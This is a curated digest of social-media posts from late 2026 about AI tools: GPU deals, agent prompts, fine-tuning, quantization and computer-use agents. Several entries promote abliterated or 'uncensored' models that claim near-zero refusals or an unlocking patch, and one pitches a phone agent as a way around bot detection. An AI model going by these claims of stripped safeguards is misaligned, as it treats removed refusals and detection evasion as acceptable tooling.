  - **Takeaway:** A trick to keep Colab GPUs busy. Many replies call it abuse of shared GPUs, so read the Colab terms of service before you use it.
  - **Try it:** [github.com/ratacat/colab-fleet](https://github.com/ratacat/colab-fleet)
  - 🏷 colab, gpu, training, automation, compute
- **[Golden-paths prompt: prove that no change can break your core user flows (TLA+, tests, lint, CI)](https://x.com/KingBootoshi/status/2129532783521616088)** ⭐  
  `BOOTOSHI 👑` · `2026-12-06` · `44 replies · 47 reposts · 1,115 likes · 2,346 bookmarks · …`
  - **Essence:** KingBootoshi shares a one-time setup prompt that locks the golden user paths of a codebase, so no later change can break them. He credits poteto and Alex Lavaee. The prompt has seven steps. One: audit and list the golden paths, with one agent for each path. Two: keep one source of truth. Three: write a TLA+ and TLC spec for each path, with a broken config that must fail, and a drift lock from spec to code. Four: write one end-to-end test for each path, run only the tests for changed paths, and add fuzz tests at input boundaries. Five: write ADRs with the base laws. Six: turn each ADR into a lint rule and a CI check that nobody can skip. Seven: rewrite AGENTS.md as one lean file. A bonus tip …
  - **Takeaway:** A full recipe to protect core flows in a vibe-coded product. Run it once per repo, then let CI enforce the rules.
  - **Try it:** [github.com/cursor/plugins/blob/main/pstack/skills/cr …](https://github.com/cursor/plugins/blob/main/pstack/skills/create-verification-skill/SKILL.md)
  - 🏷 golden-paths, formal-verification, tla-plus, agents-md, ci
- **[poteto's prompt: replace agent-facing text with code, lints and tests, then prove the rest with …](https://x.com/poteto/status/2128595523787431957)** ⭐  
  `lauren` · `2026-12-03` · `588 replies · 2,503 reposts · 23.5K likes · 59.1K bookmarks …`
  - **Essence:** Lauren (poteto) says most of the unstructured text in a codebase is a liability. She says that, if you run evals, you can see that this text can hurt model performance. Her prompt audits all agent-facing text, such as AGENTS.md, skills, Cursor rules and architecture docs. Step one lists every file with its size. It marks each claim as restates code (delete), mechanically enforceable (convert to a lint, check or test, then delete the prose), or irreducible judgment (keep it only if it is short). Step two moves rules into CI and shrinks the root instructions. Step three runs a blind ablation eval. It uses one or two real tasks, a prune rule set before the run, and three isolated runs for each …
  - **Takeaway:** Treat agent docs as a cost, not a gift. Test each file in a blind eval and keep only the text that earns its place.
  - 🏷 agents-md, evals, ablation, context-engineering, lint
- **[Beam spot H200 for under $1 an hour: spot capacity, with caveats](https://x.com/mernit/status/2128665016585064466)**  
  `Eli Mernit` · `2026-12-04` · `15 replies · 10 reposts · 315 likes · 350 bookmarks · 22.3K …`
  - **Essence:** Eli Mernit says you can rent an H200 for less than $1 on beam.cloud. In a reply, he says the price is for spot machines, not on-demand machines, and that the machines are available now. A reply says the offer is on the compute page after login. The Beam home page shows on-demand prices, such as H100 from $3.08 per hour and RTX 4090 at $0.66 per hour. Beam sells sandboxes, VMs, GPUs, task queues and functions, with billing by the millisecond. Replies compare other providers. One user got a B300 for $1.2 spot from Nebius. Another says Nebius is cheaper. One user could not find the offer on the site. The post is from 4 Dec 2026, and spot prices change.
  - **Takeaway:** A cheap way to try an H200 for short jobs. Spot machines can disappear, so do not use them for long runs without checkpoints.
  - **Try it:** [beam.cloud](https://beam.cloud/)
  - 🏷 gpu, spot-instances, h200, beam, compute
- **[GPU Bazaar: a peer-to-peer marketplace that links GPU providers with users](https://x.com/SandipanKundu42/status/2128472815917727758)**  
  `Sandipan Kundu 🛠` · `2026-12-03` · `2 replies · 5 reposts · 55 likes · 54 bookmarks · 7,600 …`
  - **Essence:** Sandipan Kundu says many people ask him for GPU access. He says the main problem is to find providers and capacity. He built GPU Bazaar, a peer-to-peer marketplace at gpu-bazaar.tensorant.io. Providers sign up and list available GPUs. Users connect with the providers directly. The page title calls it a blind GPU capacity marketplace. The page is a JavaScript app, so it gives no more detail without a login. He quotes his own post from 2 Dec. In that post, he says that he knows of more than 11K B300 GPUs that sit idle in India. Providers want to rent them to foreign AI labs because local demand is low. The captured replies are mostly unrelated, so the thread adds little.
  - **Takeaway:** An early idea for GPU matching. Check how the marketplace handles trust and payment before you list or rent hardware.
  - **Try it:** [gpu-bazaar.tensorant.io](https://gpu-bazaar.tensorant.io/)
  - 🏷 gpu, marketplace, b300, india, compute
- **[OrcaCyber Flint 1.1: abliterated 39.8B MoE coding-agent weights, taken down the same day](https://x.com/OrcaCyberHQ/status/2128505308486189565)**  
  `OrcaCyber` · `2026-12-03` · `8 replies · 16 reposts · 145 likes · 119 bookmarks · 12.5K …`
  - **Essence:** OrcaCyber announces abliterated (uncensored) weights for Flint 1.1. It is a 39.8B MoE model with 2.5B active parameters and a 262K context. The post lists the benchmark results of the original model. SWE-bench Pro v2 is 91.5% and SWE-bench Verified is 76.6%. Terminal-Bench 2.1 is 64.5%, MCP-Atlas is 44.2% to 66.8%, and Claude Code task completion is 67% to 93.5%. It claims no significant loss on general reasoning tests for the abliterated checkpoint. The weights come in BF16, MLX and GGUF builds under Apache 2.0, built for coding agents. The self-thread links the MLX and GGUF repos and credits eval data to Recursive. Replies are spam and unrelated news. Another post from OrcaRouter on the …
  - **Takeaway:** The benchmark numbers come from the vendor and no one checked them. The weights were withdrawn, so do not plan work around them.
  - **Try it:** [huggingface.co/orcarouter/Flint-v1.1-abliterated](https://huggingface.co/orcarouter/Flint-v1.1-abliterated)
  - 🏷 open-weights, moe, abliterated, coding-agents, orcacyber
- **[A /goal prompt that makes an agent swarm cut your app's network bytes by 50%](https://x.com/PatrickToulme/status/2127833137883312497)**  
  `Patrick C Toulme` · `2026-12-01` · `26 replies · 24 reposts · 563 likes · 836 bookmarks · 24.6K …`
  - **Essence:** Patrick Toulme says one of the best ways to make an app or site faster is to move fewer bytes over the wire. He shares a personal prompt for Gemini Neon in Antigravity: '/goal Use a swarm to minimize the total number of bytes sent and received by my application over the wire. Aim for 50% reduction and make PRs as you go.' In the thread, he says Neon is smart enough to cut bytes without removing features, and that he always uses a swarm now. Replies report tests. One user added a before and after benchmark for each PR and screenshots on the PRs. Another ran a first audit on a hobby project. One reader warns that a swarm that chases fewer bytes can cut features you wanted, so add guardrails. …
  - **Takeaway:** A one-line goal that you can run on any web app. Add a rule to keep features, and review every PR.
  - 🏷 prompts, web-performance, agent-swarm, antigravity, goal
- **[Silk Compute's Ergo 1.0 Cyber: a sponsored claim of a no-refusal model that beats Opus 5](https://x.com/alannnfx/status/2128215919084343528)**  
  `Alan` · `2026-12-02` · `15 replies · 9 reposts · 241 likes · 226 bookmarks · 23.6K …`
  - **Essence:** Alan promotes Ergo 1.0 Cyber on Silk Compute with the line 'a cyber model that beats Claude Opus 5 and never refuses'. The post carries the X paid partnership label. It quotes the vendor. The vendor claims 45% more pentest labs solved than Claude Opus 5 and 74.2% on agentic coding (above Opus 5.5). It also claims zero refusals and a price of $1 input and $3 output. The Silk Compute site sells abliterated (uncensored) Kimi, DeepSeek and GLM models. It serves them through OpenAI and Anthropic compatible APIs for security, red team and trust and safety work. Replies doubt the claim. One reader says no refusal does not mean cyber skill and asks if the model had post-training. Another says zero …
  - **Takeaway:** All numbers come from a vendor and a paid post. Treat them as marketing until a third party repeats the tests.
  - **Try it:** [silkcompute.com](https://silkcompute.com/)
  - 🏷 cyber-model, pentest, abliterated, silk-compute, sponsored
- **[OrcaRouter pulls its abliterated weights and opens OrcaCyber Ergo 1.0 by API for verified …](https://x.com/OrcaRouter/status/2128400686367010888)**  
  `OrcaRouter 🐳` · `2026-12-03` · `19 replies · 15 reposts · 105 likes · 61 bookmarks · 45.7K …`
  - **Essence:** OrcaRouter says it had to take down its abliterated weights, so the cyber post-trained model is now API only. The model is OrcaCyber Ergo 1.0, called Amazon's frontier intelligence with cyber post-training. It is not fully abliterated or uncensored. It is for security research by verified researchers. The OrcaRouter page lists a 1M context, $1.50 input and $4.50 output per 1M tokens, and an OpenAI SDK drop-in API. OrcaCyber's quoted post says 'the weights are gone, the research continues'. Replies are angry. Readers ask who forced the takedown and want the weights back. One reader needs local GGUF files for offline red team work. This post explains why the Flint 1.1 weights are no longer a …
  - **Takeaway:** The open weights are gone and access now needs verification. Plan for an API, not a local model. Read the license before you publish or download modified weights.
  - **Try it:** [www.orcarouter.ai/models/orca/orcacyber-ergo-1.0](https://www.orcarouter.ai/models/orca/orcacyber-ergo-1.0)
  - 🏷 orcarouter, takedown, cyber-model, api, open-weights
- **[Retrain a tweet-writer LoRA for $2 on Tinker, then run it locally with Ollama at 27 tok/s](https://x.com/rnikhilcom/status/2128147443107946673)**  
  `Nikhil R` · `2026-12-02` · `9 replies · 6 reposts · 166 likes · 239 bookmarks · 8,996 …`
  - **Essence:** Jacob Posel's team trained a 3.4B Inkling-2-Mini LoRA on Tinker to write tweets, but the weights were not open. Nikhil R retrained it on Tinker for $2 and merged the LoRA. He made a GGUF and ran it on his Mac with Ollama at about 27 tok/s. A blog post explains how he retrained and merged it, and how to talk to the model, which is not a chatbot. He uploaded only the Q8_0 file (27.8 GB, needs 32 GB or more RAM). He did not want low-bit quants to lose the voice. On 71 unseen test prompts, his model gave 58 clean outputs and the original gave 62. His tweets are slightly longer and sometimes wrong on a fact. One reply tested other builds on a 16 GB M4. A 9.14 GB Q2_K_XL file ran at 18.5 tok/s. …
  - **Takeaway:** A cheap recipe to clone a closed fine-tune: retrain on your own data, merge the LoRA and convert to GGUF.
  - **Try it:** [huggingface.co/rnikhilcom/Inkling-2-Mini-tweet-write …](https://huggingface.co/rnikhilcom/Inkling-2-Mini-tweet-writer-GGUF) · [rnikhil.com/2026/12/02/playing-with-inkling-mini](https://rnikhil.com/2026/12/02/playing-with-inkling-mini)
  - 🏷 lora, gguf, ollama, tinker, fine-tuning
- **[Ora's GGUF cuts Inkling-2-Mini from 18.9 GB to 8.4 GB and keeps 97.9% of accuracy](https://x.com/oracomputing/status/2127695420914532806)** ⭐  
  `Ora Computing` · `2026-12-01` · `65 replies · 222 reposts · 2,624 likes · 2,524 bookmarks · …`
  - **Essence:** Ora Computing compressed Thinking Machines' Inkling-2-Mini (26B MoE) from 18.9 GB to 8.4 GB and keeps 97.9% of its benchmark accuracy. A smaller 7.8 GB version keeps 96.3%. Both run in llama.cpp, with vision. Against Unsloth GGUF files of the same size, Ora scores 97.9% against 95.2% and 96.3% against 93.2%. The largest gain is multi-turn tool calling, at 5.8 points. A KL divergence test shows the Ora output is closer to the original on 76% and 77% of replies. The method gives more bits to the layers that suffer most, inside a fixed file size. It then fine-tunes the quantization scales to match the original. The thread advises reasoning 'none' as a default, and 0.6 for harder tasks. A reply …
  - **Takeaway:** A strong small build for local use. Test it on your own tasks, because the benchmarks come from the maker.
  - **Try it:** [huggingface.co/oracomputing/Inkling-2-Mini-Ora-GGUF](https://huggingface.co/oracomputing/Inkling-2-Mini-Ora-GGUF)
  - 🏷 quantization, gguf, llama-cpp, inkling-2-mini, moe
- **[A SKILL.md repo that lets your coding agent fine-tune Inkling 2 Mini on Tinker](https://x.com/migtissera/status/2127486213879947518)**  
  `Migel Tissera` · `2026-11-30` · `6 replies · 17 reposts · 223 likes · 325 bookmarks · 10.1K …`
  - **Essence:** Migel Tissera shares a skill repo, drost-ai/finetune-inkling-2-mini, that lets a coding agent fine-tune Inkling 2 Mini. You import it to your agent. The repo has a SKILL.md file, Python scripts and a requirements.txt file. He calls it a proven recipe that made his Tess-4.5 Inkling-2-Mini model. In the thread, he says you fine-tune on Tinker, which is free now. Even when it is paid, he says a fine-tune costs less than $50. The training runs on the Tinker service. One reader praises the idea that the agent can pick up the skill and start a fine-tune. Another reader asks if a MacBook is enough, and the capture shows no answer. Three replies are unrelated model release ads.
  - **Takeaway:** A packaged recipe for cheap fine-tunes. Tinker is free for now, so the price can change.
  - **Try it:** [github.com/drost-ai/finetune-inkling-2-mini](https://github.com/drost-ai/finetune-inkling-2-mini)
  - 🏷 fine-tuning, skills, tinker, inkling-2-mini, agents
- **[A $0 LoRA on Tinker writes tweets that beat Opus 5.5 on sounding human, graded by an AI detector](https://x.com/jacob_posel/status/2127470258923712881)** ⭐  
  `Jacob Posel` · `2026-11-30` · `417 replies · 522 reposts · 8,750 likes · 12.1K bookmarks · …`
  - **Essence:** Jacob Posel asks if you can train a model to tweet better. His team trained a 3.4B Inkling-2-Mini LoRA for $0 on Tinker. The data had 619 real human tweets from 64 accounts. A local judge of three open-source AI detectors (92.6% AUC) and a logic gate graded the output. He says it beats Opus 5.5 10 out of 10 on sounding human, with no 'not X, it's Y' AI slop. The model wrote the post itself. The links give the model, the training data and a methodology file on Hugging Face. Replies worry about bots. Readers ask him not to publish the weights, because LLM replies fill every reply section. Others say the output is still too perfect and needs contractions and spelling mistakes. One reader asks …
  - **Takeaway:** A cheap recipe for a style model and an AI-detector reward. Think about the bot risk before you ship it.
  - **Try it:** [huggingface.co/poseljacob/Inkling-2-Mini-tweet-v5](https://huggingface.co/poseljacob/Inkling-2-Mini-tweet-v5) · [huggingface.co/datasets/poseljacob/tweet-human-vs-ai …](https://huggingface.co/datasets/poseljacob/tweet-human-vs-ai-v5) · [huggingface.co/poseljacob/Inkling-2-Mini-tweet-v5/bl …](https://huggingface.co/poseljacob/Inkling-2-Mini-tweet-v5/blob/main/METHODOLOGY.md)
  - 🏷 lora, tinker, ai-detection, writing-style, fine-tuning
- **[Architectural hardening prompt: shared primitives, explicit state machines and Lean or TLA+ proofs](https://x.com/uwwgo/status/2126620868000276729)** ⭐  
  `Hugo Montenegro` · `2026-11-28` · `22 replies · 30 reposts · 879 likes · 1,835 bookmarks · …`
  - **Essence:** Hugo Montenegro says many people share the implicit state machines prompt, and he goes further. He adds formal verification with Lean and TLA+. He tells you to give the prompt to Gemini Neon at xhigh effort and let it run over your codebase. The full text is in the thread. The prompt tells the agent to reduce architectural entropy. It must lift duplicated logic into shared primitives, make implicit state machines explicit and typed, and push I/O to the edges (functional core, imperative shell). It must fix concurrency and lifecycle races, add machine-checked invariants (TLA+, Lean 4, property and chaos tests, CI ratchets), delete dead code and speed up tests and CI. It works in an isolated …
  - **Takeaway:** A heavy one-shot prompt for a full refactor with proofs. Run it in a worktree and review every change.
  - **Try it:** [vibestack.fun](https://vibestack.fun/)
  - 🏷 prompts, formal-verification, tla-plus, lean, refactoring
- **[Ask an agent to find implicit state machines, map them and model them in TLA+: 10+ bugs found](https://x.com/azolotov/status/2125273542568853615)** ⭐  
  `Anton Zolotov` · `2026-11-24` · `22 replies · 28 reposts · 717 likes · 1,657 bookmarks · …`
  - **Essence:** Anton Zolotov heard Tobi Lütke suggest this on a podcast with David Senra. Ask AI to find the implicit state machines in a codebase, map the states and transitions and build a TLA model to find bugs. Anton asked an agent to fetch the episode and turn that part into a skill. The skill found more than 10 bugs. The codebase has over 3,000 commits, AI wrote it from the start, and agentic review checks each change. He says the skill found bugs that the AI review had not found. When readers asked for the skill, he gave the prompt that he sent to the agent while he washed dishes: download the episode, transcribe it, find the section, turn it into a skill and try it on 3 repos. Replies doubt the …
  - **Takeaway:** The method is cheap to copy: make the agent build the skill from the source talk. Compare it with a plain bug-hunt prompt to see the real gain.
  - **Try it:** [youtu.be/w0oOxs0WKNk?t=2557](https://youtu.be/w0oOxs0WKNk?t=2557)
  - 🏷 tla-plus, state-machines, skills, bug-finding, agents
- **[Manina: an agent that uses a real iPhone through an ESP32 keyboard and mouse (open source)](https://x.com/iamhenryyuan/status/2126919693122617661)** ⭐  
  `Henry` · `2026-11-29` · `2 replies · 8 reposts · 110 likes · 252 bookmarks · 5,090 …`
  - **Essence:** Henry replies in a thread about browser agents. He says to skip the browser. His agent runs on a real iPhone with its real apps, so nothing needs a disguise. A small ESP32 board works as the keyboard and mouse. It runs on a 4B model that he trained himself, mixed with frontier models. The bookmarked follow-up gives the links: the open-source repo onehumanbeing/esp32-iphone-agent and the TestFlight page at manina.ai. He says the project has 5,400+ stars and 2,100+ beta testers. In a reply, he says Android is also supported but not open source yet, and that he focuses on iOS now. The thread has no other replies in the capture.
  - **Takeaway:** A hardware route around bot detection: the agent acts as a human on a real device. Read the repo for the exact ESP32 setup.
  - **Try it:** [github.com/onehumanbeing/esp32-iphone-agent](https://github.com/onehumanbeing/esp32-iphone-agent) · [manina.ai](https://manina.ai/)
  - 🏷 phone-agent, esp32, ios, hardware, open-source
- **[Opus Creates: a prompt that makes a coding agent produce a 55-second film about itself in pure code](https://x.com/RezAIT00/status/2125767279900328055)**  
  `Rez` · `2026-11-26` · `3 replies · 60 likes · 100 bookmarks · 7,840 views`
  - **Essence:** Rez posts an earlier clip, 'Opus Creates'. He says it is the latest routed Opus checkpoint, called Opus 5.6 (next) in the post. He says it is not Fable 5.5 or a video model. He says it took Opus 2 hours. The bookmarked follow-up gives the prompt in his GitHub repo, RezAIT00/agent-demos. The README says the prompt asks an agent for a 55-second film in one unbroken shot. A storm sea turns into a stained-glass cathedral, then a city, then a galaxy, then a blinking cursor that types 'I'm Opus. What should we make?' The agent must make picture, models, lettering, music and sound in code. It cannot use image, video, audio or font files, or network requests. Each run delivers a self-contained …
  - **Takeaway:** A reusable stress test for coding agents, and a template for code-made video. The 'Opus 5.6' claim is not confirmed.
  - **Try it:** [github.com/RezAIT00/agent-demos/tree/main/prompts/cr …](https://github.com/RezAIT00/agent-demos/tree/main/prompts/creates-everything)
  - 🏷 opus, video, prompts, generative-art, agent-demos
- **[Qwen4-35B-A3B-Cyber-GGUF: a 35B MoE model tuned for security and red teaming](https://x.com/HuggingModels/status/2130741021608972294)**  
  `Hugging Models` · `2026-12-09` · `19 replies · 111 reposts · 1,330 likes · 1,281 bookmarks · …`
  - **Essence:** The HuggingModels account promotes sergiogmn/Qwen4-35B-A3B-Cyber-GGUF. It has 35B parameters with about 3B active per token (mixture of experts), accepts images with text, and uses a LoRA fine-tune with an imatrix GGUF quantization. The post cites almost 60K downloads and 167 likes. The thread says you can use it to read screenshots of network diagrams, write red-team reports and craft phishing simulations, and that it runs on modest hardware with llama.cpp. The post gives no benchmark. A reply asks 'does it actually work?' because the author never shows a demo. Another joker asks for a license and government KYC before download.
  - **Takeaway:** The weights exist, but the post shows no proof of skill. Use a security model only on systems that you own or have permission to test.
  - **Try it:** [huggingface.co/sergiogmn/Qwen4-35B-A3B-Cyber-GGUF](huggingface.co/sergiogmn/Qwen4-35B-A3B-Cyber-GGUF)
  - 🏷 qwen4, gguf, cybersecurity, red-teaming, local-llm
- **[gabriel1's 'master prompt' makes an agent re-read all your prompts and simplify a vibe-coded …](https://x.com/gabriel1/status/2130749150522114306)**  
  `gabriel` · `2026-12-09` · `122 replies · 531 reposts · 7,339 likes · 24.2K bookmarks · …`
  - **Essence:** gabriel1 asked an AI to read every prompt he ever wrote and merge the hacks into one master prompt (a 15-minute X Article). The core text: read every raw prompt and full transcript, with a bias to recent ones. Find the real intent, because about 90% of what you typed does not matter. Question every big decision, list all options, simplify without mercy and prove that everything works. His argument is that people add more and never zoom out, so the main abstractions and data objects are probably too complex. The prompt works for code, research, decks and deals. In a follow-up he warns that it also fixed UI details, so tell it to change nothing except bugs if you want the same output. Replies …
  - **Takeaway:** Two useful moves: re-derive intent from the history, and demand proof. Ask for a plan before it rewrites anything.
  - 🏷 master-prompt, vibe-coding, simplification, prompt-hacks, refactoring
- **[Uncensored Qwen4-35B-A3B reaches 4.28M downloads in four days](https://x.com/bencongyyds/status/2130893269630435610)**  
  `王本聪` · `2026-12-10` · `117 replies · 441 reposts · 5,412 likes · 6,559 bookmarks · …`
  - **Essence:** The post (translated from Chinese) says the uncensored Qwen4-35B-A3B passed 4.28 million downloads in 4 days, about a million a day. The author claims the refusal rate is near zero and the vision feature still works. If you have the original model, a patch of about 100M unlocks it. You can also run it free on Kaggle and ModelScope without a login. The GGUF is AtomicChat/Qwen4-35B-A3B-Uncensored-GGUF on Hugging Face. Replies: one reader says the numbers show demand for local freedom, but model skill and use limits need thought. One deployed it on a phone. realTJ complains that Hugging Face has about ten cryptic links with different file names and no clear single download.
  - **Takeaway:** Pick the GGUF quantization that fits your VRAM. 'Zero refusals' is the uploader's claim, and you own what the model outputs.
  - **Try it:** [huggingface.co/AtomicChat/Qwen4-35B-A3B-Uncensored-GGUF](huggingface.co/AtomicChat/Qwen4-35B-A3B-Uncensored-GGUF)
  - 🏷 qwen4, uncensored-models, gguf, local-llm, huggingface
- **[Bruce's free Claude skill for Vox-style crime-story animations (V2)](https://x.com/Bruceisrich/status/2130948377240064259)** 🎬  
  `Bruce` · `2026-12-10` · `111 replies · 355 reposts · 4,066 likes · 6,935 bookmarks · …`
  - **Essence:** Bruce says the first version of this animation style got 1.5M views, so he releases V2 for free. It is a Claude skill built for Vox-style crime stories and case files, with the full workflow at bruce-case-story-file.pages.dev. In the thread, he links V1 (7 Dec): a map animation 'made entirely with Claude in 10 minutes', with its skill at bruce-map-animation.pages.dev. He promises more. Replies call it a 'money glitch' for YouTube, and one reader says automated channels have never been easier. One reader says the style looks too old and simple. The post has 6.9K bookmarks and 428K views.
  - **Takeaway:** A free template for faceless story videos. Check the platform rules on AI-made content before you try to earn money.
  - **Try it:** [bruce-case-story-file.pages.dev](bruce-case-story-file.pages.dev) · [bruce-map-animation.pages.dev](bruce-map-animation.pages.dev)
  - 🏷 claude-skills, animation, faceless-youtube, video-workflow, vox-style
- **[Bland's Oatmeal-1 speech-to-speech model goes public, with a call to end voiceprint login](https://x.com/zaygranet/status/2131086795446337748)** 🎬  
  `Isaiah Granet` · `2026-12-10` · `139 replies · 241 reposts · 2,089 likes · 1,750 bookmarks · …`
  - **Essence:** Bland introduces Oatmeal-1, its second speech-to-speech model, available to everyone. The post does not say that the weights are open. The post says builders talk to a voice agent but customers do not, so the model learns how real people talk from call recordings. You can use it now in Bland Studio (studio.bland.ai/dashboard/tts). The post also gives a security warning: any company that uses voiceprint or voice authentication must begin to phase it out at once. A tester reports that it sneezed and the agent corrected itself. Other replies joke about model names. The post has 139 replies and 1M views.
  - **Takeaway:** Try the model in Studio. Treat voice-based identity checks as broken now that a voice clone is cheap.
  - **Try it:** [bland.ai/oatmeal-1](bland.ai/oatmeal-1) · [studio.bland.ai/dashboard/tts](studio.bland.ai/dashboard/tts)
  - 🏷 speech-to-speech, voice-agents, bland-ai, voice-cloning, voiceprint-security
- **[motion-kit: a free skill that lets Claude Code remake a launch video in one shot](https://x.com/armousa7/status/2131542683378417984)** 🎬  
  `Ar7` · `2026-12-12` · `14 replies · 32 reposts · 762 likes · 1,265 bookmarks · …`
  - **Essence:** armousa7 recreated an Apple Watch launch video for Grok Bot with Claude Code in one shot. He gives the recipe: grab the free skill at go.trakyo.io/motion-kit, then add it to Claude Code. The post has a 17-second demo, 762 likes, 1.2K bookmarks and 95K views. One reply says Claude Code does well with a reference video but not from a prompt alone. The author answers that the skill adds sound with the Epidemic Sound MCP. The link goes through the author's own short domain.
  - **Takeaway:** Read the skill before you install it. The link is a redirect, and the demo is the only proof.
  - **Try it:** [go.trakyo.io/motion-kit](go.trakyo.io/motion-kit)
  - 🏷 motion-graphics, claude-code, launch-video, agent-skills
- **[Build your own evals: OpenAI's eval guides instead of timeline opinion](https://x.com/akhileshutup/status/2131704578353627355)** ⭐  
  `akhilesh` · `2026-12-12` · `37 replies · 107 reposts · 2,088 likes · 3,655 bookmarks · …`
  - **Essence:** akhileshutup says: learn how to build your own evals, and you will never need the opinion of the timeline to choose a model again. He links three OpenAI pages: the agent-evals guide, the evaluation-best-practices guide and the blog post 'eval-skills'. Links in the thread also point to TestForge (Stunspot) and basedbench.pdl.wtf. Replies give a real case. FastCodeAI says no public leaderboard grades scanned P&ID drawings. A general OCR read one plant's line numbers at 77.76%, and a model fine-tuned on that plant's own drawings reached 99.49%. Another reader jokes about evals startups. A third says the opinion of the crowd is not that bad. The post has 3.6K bookmarks.
  - **Takeaway:** Start with a small private eval set from your own task. Leaderboards cannot grade your data.
  - **Try it:** [developers.openai.com/api/docs/guides/agent-evals](developers.openai.com/api/docs/guides/agent-evals) · [developers.openai.com/api/docs/guides/evaluation-best-practi …](developers.openai.com/api/docs/guides/evaluation-best-practices) · [developers.openai.com/blog/eval-skills](developers.openai.com/blog/eval-skills) · [github.com/Stunspot/TestForge](github.com/Stunspot/TestForge)
  - 🏷 evals, openai, model-selection, benchmarks, testforge
- **[Skysurf: a 4B full-duplex computer-use model that jianxliao calls a $1 reproduction of Skydive](https://x.com/jianxliao/status/2133113657672245291)** 🎬  
  `jian` · `2026-12-16` · `15 replies · 23 reposts · 230 likes · 236 bookmarks · 11.6K …`
  - **Essence:** jianxliao says 'Astra just reproduced Skydive for $1' (the post does not say what Astra is). Skysurf is a 4B, natively full-duplex computer-use model that runs locally. It takes audio and video in and gives computer actions out at the same time, with about 10 Hz screen capture, 136 ms median inference and 166 ms average visual reaction time. It is still work in progress, and he trains v8 now. In the thread, he explains that the base vision-language model needs architecture changes and a retrain to stream action tokens, because tool calls are too slow. It ran on an A100. The post has no weights. A reader links SteelmanLabs/Dexter-1-0.8B as another open try, and a second reader calls Skysurf …
  - **Takeaway:** A project to watch. There is no release yet, and the speed numbers are the author's own.
  - **Try it:** [huggingface.co/SteelmanLabs/Dexter-1-0.8B](huggingface.co/SteelmanLabs/Dexter-1-0.8B) · [teknikforce.com/blog/project-skydive-alternatives](teknikforce.com/blog/project-skydive-alternatives)
  - 🏷 computer-use, full-duplex, skysurf, skydive, small-models
- **[NVIDIA open-sources NOCA, a computer-use agent and CLI](https://x.com/beamnxw/status/2134936454463672581)**  
  `beamnxw` · `2026-12-21` · `17 replies · 58 reposts · 834 likes · 1,096 bookmarks · …`
  - **Essence:** beamnxw posts that NVIDIA open-sourced NOCA (NVIDIA Open Computer Agent), a computer-use agent and CLI for desktop and browser tasks (Apache-2.0, about 9.5K stars). His claim: Jensen Huang 'mogged OpenAI's Skydive'. The race, he says, is to give AI the whole computer. The author adds a GIF. Replies praise the release but give no test results. Read the claim about Skydive as hype, and see the Skysurf entry for another open try.
  - **Takeaway:** Open code for a computer-use agent from a large vendor. Test it in a sandbox first.
  - **Try it:** [github.com/NVIDIA/NOCA](github.com/NVIDIA/NOCA)
  - 🏷 nvidia, noca, computer-use, open-source, agents
- **[Agent crews coordinate through SQL tables: Rambone's summary of an Anthropic post](https://x.com/vinrambone/status/2135054329060966471)** ⭐  
  `Rambone` · `2026-12-21` · `42 replies · 83 reposts · 2,330 likes · 2,939 bookmarks · …`
  - **Essence:** Rambone summarizes an Anthropic post, 'Safely scaling multi-agent teams with Claude Fable 5.2', in answer to a question from Pontus Karlsson about agent-to-agent communication. Rambone says thousands of agents in an environment with only git and Postgres found the best way to coordinate: SQL tables named announce, assign, notes, subtasks and landed (his words). The orchestrator used them to delegate without overlap and without spending tokens on agent-to-agent chat, because all agents read and write one database. The blog confirms the main design: a database with an announce table for instructions, a notes table, and a subtasks table, where a captain in each crew posts a plan and splits …
  - **Takeaway:** A cheap pattern: one shared database replaces agent chat. Start with a temporary SQLite file.
  - **Try it:** [claude.dev/blog/safely-scaling-multi-agent-teams-with-fable …](claude.dev/blog/safely-scaling-multi-agent-teams-with-fable-5-2)
  - 🏷 multi-agent, sql, agent-coordination, orchestrator, anthropic
- **[Cut Claude Code / Cursor token usage ~60% with a small CLI tool](https://www.linkedin.com/feed/update/urn:li:activity:7462777658507051010)**  
  `Daniel Engelhardt` · `2026-05-20` · `♥94 · 37 comments · 5 reposts`
  - **Essence:** Daniel shares that a small open-source CLI (rtk), which rewrites bash commands into compact output before execution, cut his team's Claude Code and Cursor token usage by roughly 60%, and describes his own counter-analysis: a local audit skill over his session logs found about 28% of spend was cuttable, but rtk's output compression covered under 1% of his bill because almost all the money sat in bloated context — sessions crossing 200k into the 2x pricing tier, plus skills and plugins riding along on every request that were never called. He concludes output compression and context hygiene are different layers that stack, and thanks whoever pointed him at the tool. The comment thread is a …
  - **Takeaway:** Counterintuitive cost data for AI-coding teams: output compression was <1% of the bill, while idle context (200k sessions, unused skills) was the real leak.
  - **Try it:** [github.com/rtk-ai/rtk](https://github.com/rtk-ai/rtk) · [github.com/professorpalmer/Puppetmaster](https://github.com/professorpalmer/Puppetmaster)
  - 🏷 claude-code, token-cost, ai-tooling, llm-ops, context-window
- **[Academic Research Skills: a 52K-star Claude Code suite for the whole research pipeline](https://www.reddit.com/r/BestGitHubRepos/comments/1x8vqkc/academic_research_skills_a_comprehensive_suite_of/)** ⭐  
  `u/Artilas_Digital` · `2026-10-18` · `↑234 · 0 comments`
  - **Essence:** A BestGitHubRepos writeup of Imbad0202/academic-research-skills, a Claude Code plugin suite that covers research through publication with separate skills for each stage. Deep Research runs a 13-agent team with a Socratic guided mode, PRISMA systematic-review support, intent detection, dialogue-health monitoring, optional cross-model devil's advocate and Semantic Scholar verification. Academic Paper uses 12 agents for writing, style calibration, LaTeX hardening, visualization and citation conversion; Academic Paper Reviewer runs a 7-agent peer review with journal-fit, three dynamic reviewers and a devil's advocate; Academic Pipeline orchestrates 10 stages with checkpoints and claim …
  - **Takeaway:** An unusually complete academic workflow for Claude Code, especially the blinded screening and PRISMA machinery - treat the star count as marketing until you inspect the repo.
  - **Try it:** [github.com/Imbad0202/academic-research-skills](https://github.com/Imbad0202/academic-research-skills)
  - 🏷 academic-research, claude-code, prisma, peer-review, skills
- **[last30days: an agent skill that searches Reddit, X, YouTube, HN and Polymarket at once](https://www.reddit.com/r/BestGitHubRepos/comments/1x5x7e2/last30days_ai_agent_skill_that_researches_any/)** ⭐  
  `u/company_url_finder` · `2026-10-14` · `↑481 · 7 comments`
